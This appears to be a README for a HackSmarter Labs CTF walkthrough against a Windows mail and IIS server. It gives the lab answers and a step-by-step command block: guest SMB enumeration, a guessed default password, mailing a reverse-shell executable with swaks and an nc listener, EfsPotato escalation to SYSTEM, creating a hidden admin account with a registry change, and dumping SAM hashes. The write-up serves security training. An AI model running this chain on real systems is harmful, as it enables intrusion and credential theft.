<div align="center">

<img src="assets/evasive-hero.png" alt="Evasive — HackSmarter Labs Windows Mail & Web CTF walkthrough" width="920"/>

# Evasive — HackSmarter Labs Walkthrough

**Windows CTF Assessment** · **SMB · Mail · Internal Executable · KeePass · IIS · EfsPotato · SAM**

[![Platform](https://img.shields.io/badge/PLATFORM-HackSmarter%20Labs-7c3aed?style=for-the-badge)](https://www.hacksmarter.org/)
[![Category](https://img.shields.io/badge/CATEGORY-Windows%20%C2%B7%20Mail%20%C2%B7%20IIS-0ea5e9?style=for-the-badge)](#)
[![Status](https://img.shields.io/badge/STATUS-SYSTEM-22c55e?style=for-the-badge)](#)
[![Author](https://img.shields.io/badge/AUTHOR-Sharat%20S%20Unnithan-111827?style=for-the-badge&logo=github)](https://github.com/SHARAT-S-UNNITHAN)

**Target:** `10.0.17.193` · `winserver01.hs`  
**Date:** 2026-12-23 UTC  
**Author:** [Sharat S Unnithan](https://github.com/SHARAT-S-UNNITHAN)

[📖 Full Walkthrough](Guide.md) · [✅ Answers](answers.txt) · [🗂 Evidence](evidence/) · [📝 Raw Notes](Evasive_Walkthrough.txt)

</div>

---

## 🏆 Answers at a Glance

| Question | Answer | Where it came from |
| :--- | :--- | :--- |
| **What is the name of the company that is being bought?** | `AI is the Future Corp` | `C:\Users\alfonso\Desktop\merger_info.pdf`, readable from the `alfonso` reverse shell and exfiltrated through the writable `docs` SMB share. The memo names the company being bought. |
| **What is the NTLM hash of the administrator user?** | `4366ec0f86e29be2a4a5e87a1ba922ec` | SAM dump after SYSTEM escalation. EfsPotato (`SeImpersonatePrivilege` on `iis apppool\defaultapppool`) created local admin `0xb0b`; `nxc smb ... --sam` returned the Administrator record `Administrator:500:aad3b435b51404eeaad3b435b51404ee:4366ec0f86e29be2a4a5e87a1ba922ec:::`. |
| **What is the credit card number of the compromised user?** | `1234-5555-6666-8521` | Unlocked KeePass window on `alfonso`'s active console session (Session 1). A hidden full-screen capture taken through the shell shows the stored card number. |

> **Public-release note:** The three required answers are published above as the lab deliverables. The KeePass database (`Database.kdbx`), payload binaries/source, the ASPX webshell, raw console captures, and the attacker VPN IP (`<ATTACKER_IP>`) are redacted and remain outside this repository.

---

## 🗺️ Attack Path

```mermaid
flowchart TD
    A["Nmap 10.0.17.193<br/>SMTP 25/587 · IIS 80 · POP3 110 · IMAP 143<br/>SMB 139/445 · RDP 3389 · WinRM 5985"] --> B["Guest SMB<br/>docs share READ · RID users: alfonso, roger"]
    B --> C["docs PDFs<br/>mail_doc.pdf asks for an EXE by email<br/>old_user_setup_doc.pdf: NewUser2024! default"]
    C --> D["Year-based default<br/>roger:NewUser2025! (single try, no brute force)"]
    D --> E["SMTP as roger@winserver01.hs<br/>mailed executable to alfonso@winserver01.hs"]
    E --> F["Reverse shell callback<br/>winserver01\\alfonso · C:\\Windows\\Tasks\\mail"]
    F --> G["Read Desktop/Documents<br/>merger_info.pdf · Database.kdbx · mail.ps1"]
    G --> H["merger_info.pdf<br/>AI is the Future Corp"]
    G --> I["Hidden console screenshot<br/>KeePass open in Session 1"]
    I --> J["Credit card<br/>1234-5555-6666-8521"]
    F --> K["Upload ASPX webshell<br/>C:\\inetpub\\wwwroot\\shell.aspx"]
    K --> L["iis apppool\\defaultapppool<br/>SeImpersonatePrivilege enabled"]
    L --> M["EfsPotato<br/>nt authority\\system"]
    M --> N["Create 0xb0b admin<br/>LocalAccountTokenFilterPolicy=1"]
    N --> O["nxc smb --sam<br/>Administrator NTLM: 4366ec0f86e29be2a4a5e87a1ba922ec"]
```

```text
Nmap: SMTP 25/587 · IIS 80 · POP3 110 · IMAP 143 · SMB 139/445 · RDP 3389 · WinRM 5985
  ──▶ Guest SMB: docs share READ; RID users alfonso, roger
  ──▶ docs PDFs: mail_doc.pdf (alfonso asks Roger for an EXE by email)
                 old_user_setup_doc.pdf (default password NewUser2024!)
  ──▶ Year-based default password NewUser2025! authenticates roger
      (single attempt — no brute force against the anti-bruteforce mail service)
  ──▶ Send executable reverse shell by SMTP as roger@winserver01.hs
      to alfonso@winserver01.hs
  ──▶ Shell callback as winserver01\alfonso from C:\Windows\Tasks\mail
  ──▶ Read merger_info.pdf → AI is the Future Corp
  ──▶ Read Database.kdbx / session state; hidden screenshot of active console
  ──▶ KeePass open in Session 1 → credit card 1234-5555-6666-8521
  ──▶ Upload ASPX webshell to C:\inetpub\wwwroot\shell.aspx
  ──▶ iis apppool\defaultapppool with SeImpersonatePrivilege enabled
  ──▶ EfsPotato → nt authority\system
  ──▶ Create local admin 0xb0b, enable LocalAccountTokenFilterPolicy=1
  ──▶ SAM dump → Administrator NTLM hash 4366ec0f86e29be2a4a5e87a1ba922ec
```

---

## 📸 Screenshot Walkthrough

> All screenshots are sanitized terminal renders derived from the actual lab console transcripts, plus one cropped frame from the live KeePass session capture. Required answers are shown in the final screenshots; the attacker VPN address is redacted as `<ATTACKER_IP>`. Raw captures, `Database.kdbx`, payloads and the webshell remain outside this repository.

<table>
  <tr>
    <td width="33%" valign="top">
      <img src="assets/screenshots/01-recon-nmap.png" alt="Nmap scan of 10.0.17.193 showing mail, IIS, SMB, RDP and WinRM"/>
      <br/><sub><b>01 · Recon</b> — Nmap identifies the Windows Server 2022 host `winserver01.hs` with hMailServer SMTP/POP3/IMAP, IIS on 80, SMB, RDP and WinRM.</sub>
    </td>
    <td width="33%" valign="top">
      <img src="assets/screenshots/02-smb-guest-enum.png" alt="Guest SMB enumeration reveals the readable docs share and users alfonso and roger"/>
      <br/><sub><b>02 · Guest SMB</b> — Anonymous/guest SMB lists the readable `docs` share and RID enumeration returns the users `alfonso` and `roger`.</sub>
    </td>
    <td width="33%" valign="top">
      <img src="assets/screenshots/03-docs-pdfs-passwords.png" alt="docs share PDFs reveal the mail request and the NewUser2024 default password"/>
      <br/><sub><b>03 · docs PDFs</b> — `mail_doc.pdf` asks Roger to send an EXE by email (author `alfonso@winserver01.hs`); `old_user_setup_doc.pdf` gives the default `NewUser2024!`.</sub>
    </td>
  </tr>
  <tr>
    <td width="33%" valign="top">
      <img src="assets/screenshots/04-roger-mail-executable.png" alt="roger:NewUser2025! authenticates and a mail with an executable is sent to alfonso"/>
      <br/><sub><b>04 · roger + mail</b> — The year-based default `NewUser2025!` authenticates `roger`; the reverse-shell executable is mailed to `alfonso@winserver01.hs`.</sub>
    </td>
    <td width="33%" valign="top">
      <img src="assets/screenshots/05-alfonso-shell.png" alt="Reverse shell connects back as winserver01\alfonso and lists Desktop and Documents"/>
      <br/><sub><b>05 · alfonso shell</b> — The callback lands as `winserver01\alfonso` from `C:\Windows\Tasks\mail`; Desktop and Documents expose `merger_info.pdf`, `Database.kdbx` and `mail.ps1`.</sub>
    </td>
    <td width="33%" valign="top">
      <img src="assets/screenshots/06-merger-info-company.png" alt="merger_info.pdf reveals the company being bought is AI is the Future Corp"/>
      <br/><sub><b>06 · Company answer</b> — `merger_info.pdf`, staged on `C:\Docs` and pulled over guest SMB, names the company being bought: `AI is the Future Corp`.</sub>
    </td>
  </tr>
  <tr>
    <td width="33%" valign="top">
      <img src="assets/screenshots/07-keepass-credit-card.png" alt="KeePass window on alfonso's console reveals the credit card number 1234-5555-6666-8521"/>
      <br/><sub><b>07 · KeePass credit card</b> — Cropped frame from the live console capture: the unlocked KeePass entry shows `1234-5555-6666-8521`.</sub>
    </td>
    <td width="33%" valign="top">
      <img src="assets/screenshots/08-iis-webshell-seimpersonate.png" alt="ASPX webshell runs as iis apppool\defaultapppool with SeImpersonatePrivilege enabled"/>
      <br/><sub><b>08 · IIS webshell</b> — The ASPX shell in `C:\inetpub\wwwroot` runs as `iis apppool\defaultapppool`; `whoami /priv` shows `SeImpersonatePrivilege` enabled.</sub>
    </td>
    <td width="33%" valign="top">
      <img src="assets/screenshots/09-efspotato-system.png" alt="EfsPotato elevates from IIS app pool to nt authority\system"/>
      <br/><sub><b>09 · EfsPotato → SYSTEM</b> — `EfsPotato.cs` compiled on target with the .NET Framework `csc.exe`; running `EfsPotato.exe whoami` returns `nt authority\system`.</sub>
    </td>
  </tr>
  <tr>
    <td width="33%" valign="top">
      <img src="assets/screenshots/10-sam-admin-ntlm-hash.png" alt="SAM dump reveals Administrator NTLM hash 4366ec0f86e29be2a4a5e87a1ba922ec"/>
      <br/><sub><b>10 · SAM dump</b> — EfsPotato creates local admin `0xb0b` and sets `LocalAccountTokenFilterPolicy=1`; remote `nxc smb --sam` exposes the Administrator NTLM hash.</sub>
    </td>
    <td width="33%" valign="top">
      <img src="assets/screenshots/11-answers-summary.png" alt="Evasive answers summary: AI is the Future Corp, Administrator NTLM 4366ec0f86e29be2a4a5e87a1ba922ec, credit card 1234-5555-6666-8521"/>
      <br/><sub><b>11 · Answers summary</b> — All three Evasive objectives captured from the live lab.</sub>
    </td>
    <td width="33%" valign="top">
      <img src="assets/evasive-hero.png" alt="Evasive walkthrough hero banner with the full attack chain"/>
      <br/><sub><b>Hero banner</b> — Mail → SMB → PDFs → alfonso → KeePass → IIS → EfsPotato → SYSTEM.</sub>
    </td>
  </tr>
</table>

---

## 🧭 Key Findings

| Step | Finding | Why it matters |
| :--- | :--- | :--- |
| **Recon** | Windows Server 2022, host `winserver01.hs`; SMTP/POP3/IMAP, IIS 10.0, SMB, RDP and WinRM open | Exposes both the mail attack surface and the IIS web-shell path |
| **Guest SMB** | `docs` share readable; RID enumeration lists `alfonso` and `roger` | Unauthenticated data leak provides usernames and internal documents |
| **docs PDFs** | `mail_doc.pdf` asks Roger for an EXE by email; `old_user_setup_doc.pdf` gives default `NewUser2024!` | Reveals the internal mail-execution workflow and the password pattern |
| **Weak/default creds** | `roger:NewUser2025!` works over SMB/POP3/SMTP | Single guessed year variant — avoids tripping the mail anti-bruteforce control |
| **Internal mail execution** | Executable mailed to `alfonso@winserver01.hs` gets executed and returns a shell as `winserver01\alfonso` | Trusted internal sender bypasses the mail workflow; alfonso has an active desktop session |
| **Credentials & data exposure** | `merger_info.pdf` and `Database.kdbx` readable from alfonso's profile; KeePass open in active session | Gives company name by direct file read; screen capture reveals stored credit card |
| **IIS app pool** | ASPX shell in `C:\inetpub\wwwroot` runs as `iis apppool\defaultapppool` with `SeImpersonatePrivilege` | Token-impersonation primitive for local privilege escalation |
| **EfsPotato** | `SeImpersonatePrivilege` → `nt authority\system` via MS-EFSR EfsRpcEncryptFileSrv | Full SYSTEM access; enables local admin creation and SAM dump |
| **SAM dump** | Administrator NTLM `4366ec0f86e29be2a4a5e87a1ba922ec` | Final required answer and a reusable admin credential hash |

---

## 📁 Repository Structure

```text
Evasive/
├── README.md                     ← overview, answers, attack path, screenshots
├── Guide.md                      ← full step-by-step walkthrough
├── answers.txt                   ← three required answers + chain summary
├── Evasive_Walkthrough.txt       ← plain-text walkthrough notes
├── .gitignore                    ← blocks databases, binaries, webshells, captures
├── assets/
│   ├── evasive-hero.png          ← hero banner
│   └── screenshots/
│       ├── 01-recon-nmap.png
│       ├── 02-smb-guest-enum.png
│       ├── 03-docs-pdfs-passwords.png
│       ├── 04-roger-mail-executable.png
│       ├── 05-alfonso-shell.png
│       ├── 06-merger-info-company.png
│       ├── 07-keepass-credit-card.png
│       ├── 08-iis-webshell-seimpersonate.png
│       ├── 09-efspotato-system.png
│       ├── 10-sam-admin-ntlm-hash.png
│       └── 11-answers-summary.png
└── evidence/
    ├── recon_nmap_redacted.txt
    ├── smb_guest_docs_redacted.txt
    ├── mail_delivery_shell_redacted.txt
    ├── alfonso_exfil_redacted.txt
    ├── iis_efspotato_system_redacted.txt
    └── sam_admin_ntlm_redacted.txt
```

---

## ⚠️ Private Artifacts Not Included — and Why

> The following are **not** committed to this public repository and remain in private engagement storage:

| Artifact | Why Not Published |
|---|---|
| KeePass database `Database.kdbx` | Live credential store; contains secrets beyond the required answer |
| Reverse-shell payload binary/source (`0xb0b.exe`, Go/C code) | Live payload; session- and infrastructure-specific |
| ASPX webshell (`shell.aspx`) and EfsPotato source/binary | Live exploitation tooling; trivially reusable and environment-specific |
| Attacker VPN/tunnel IP and callback details | Infrastructure-specific; redacted as `<ATTACKER_IP>` |
| Raw console captures and raw screenshots | Could contain session data, tokens or unrelated system detail |
| `mail.ps1` and other internal scripting beyond summary | Not required to explain the chain; contains host-specific processing logic |
| Full SAM dump lines beyond the Administrator answer | Unneeded credential material for other accounts |

> **Why this is safe for the walkthrough:** Every private artifact is represented by a sanitized evidence transcript, the exact command used, and an explanation of what it demonstrated. A reader can reproduce the technique in an authorized lab without the repository distributing live databases, binaries, webshells or session captures.

> **No cleanup is claimed:** the live lab run did not include a cleanup phase. Artifacts such as the `0xb0b` account, `shell.aspx`, and EfsPotato files were created on the target during the exercise and are not presented as removed.

> **This walkthrough is for authorized lab assessment and defensive learning only.** Do not run these techniques against systems you do not own or have explicit written permission to test.

---

## 🚀 Quick Start — Reproducing in the Lab

```bash
# 1. Recon
nmap -Pn -n -p 25,80,110,135,139,143,445,587,3389,5985 --open -sV 10.0.17.193

# 2. Guest SMB: enumerate shares/users and pull the docs PDFs
nxc smb 10.0.17.193 -u guest -p '' --shares
nxc smb 10.0.17.193 -u guest -p '' --rid
smbclient //10.0.17.193/docs -U 'guest%' \
  -c 'get mail_doc.pdf; get old_user_setup_doc.pdf'
pdftotext mail_doc.pdf -
pdftotext old_user_setup_doc.pdf -

# 3. Year-based default password (single attempt — respect anti-bruteforce rule)
nxc smb 10.0.17.193 -u roger -p 'NewUser2025!' --shares

# 4. Compile a reverse-shell EXE, start listener, mail it as roger to alfonso
#    (payload omitted from this repo; use your own authorized lab tooling)
nc -lvnp 4445
swaks --to 'alfonso@winserver01.hs' --from 'roger@winserver01.hs' \
  --header 'Subject: mail_doc - executable' \
  --body 'Here is the executable you asked for:' \
  --attach-type application/octet-stream \
  --server 10.0.17.193 --port 25 --auth LOGIN \
  --auth-user 'roger@winserver01.hs' --auth-password 'NewUser2025!' \
  --attach @payload.exe

# 5. From the alfonso shell, stage the evidence on C:\Docs and fetch as guest
#    copy C:\Users\alfonso\Desktop\merger_info.pdf C:\Docs
#    copy C:\Users\alfonso\Documents\Database.kdbx C:\Docs
smbclient //10.0.17.193/docs -U 'guest%' -c 'get merger_info.pdf'
pdftotext merger_info.pdf -

# 6. Capture the active console (KeePass open) with a hidden screenshot helper
#    (PowerShell System.Windows.Forms/System.Drawing CopyFromScreen), hide
#    cmd/powershell windows, save to C:\Docs\screen2.png, fetch over SMB.

# 7. IIS WEB SHELL (source omitted) → iis apppool\defaultapppool, then:
#    whoami /priv   # confirm SeImpersonatePrivilege Enabled
#    download and compile EfsPotato.cs with .NET Framework csc.exe:
#    C:\Windows\Microsoft.NET\Framework\v4.0.30319\csc.exe /nologo \
#      /out:C:\Windows\Temp\EfsPotato.exe C:\Windows\Temp\EfsPotato.cs \
#      -nowarn:1691,618
#    EfsPotato.exe whoami   # → nt authority\system

# 8. Create local admin + enable remote token filtering bypass via EfsPotato
#    EfsPotato.exe "cmd.exe /c net user 0xb0b Password123! /add && net localgroup administrators 0xb0b /add"
#    EfsPotato.exe "cmd.exe /c reg add HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v LocalAccountTokenFilterPolicy /t REG_DWORD /d 1 /f"

# 9. Dump SAM
nxc smb 10.0.17.193 -u 0xb0b -p 'Password123!' --sam
# → Administrator:500:aad3b435b51404eeaad3b435b51404ee:4366ec0f86e29be2a4a5e87a1ba922ec:::
```

---

## 📚 References

- **Platform:** [HackSmarter Labs](https://www.hacksmarter.org/)
- **Mail server:** hMailServer (SMTP 25/587, POP3 110, IMAP 143)
- **Web server:** Microsoft IIS 10.0 on Windows Server 2022
- **Privilege escalation:** EfsPotato (MS-EFSR `EfsRpcEncryptFileSrv`) with `SeImpersonatePrivilege`
- **Full step-by-step walkthrough:** [Guide.md](Guide.md)
- **Sanitized transcripts:** [evidence/](evidence/)
- **Required answers:** [answers.txt](answers.txt)

---

*Private engagement material is excluded per the "Private Artifacts Not Included — and Why" policy above. Screenshots are sanitized renders of the lab transcripts, except the credited KeePass credit-card crop.*
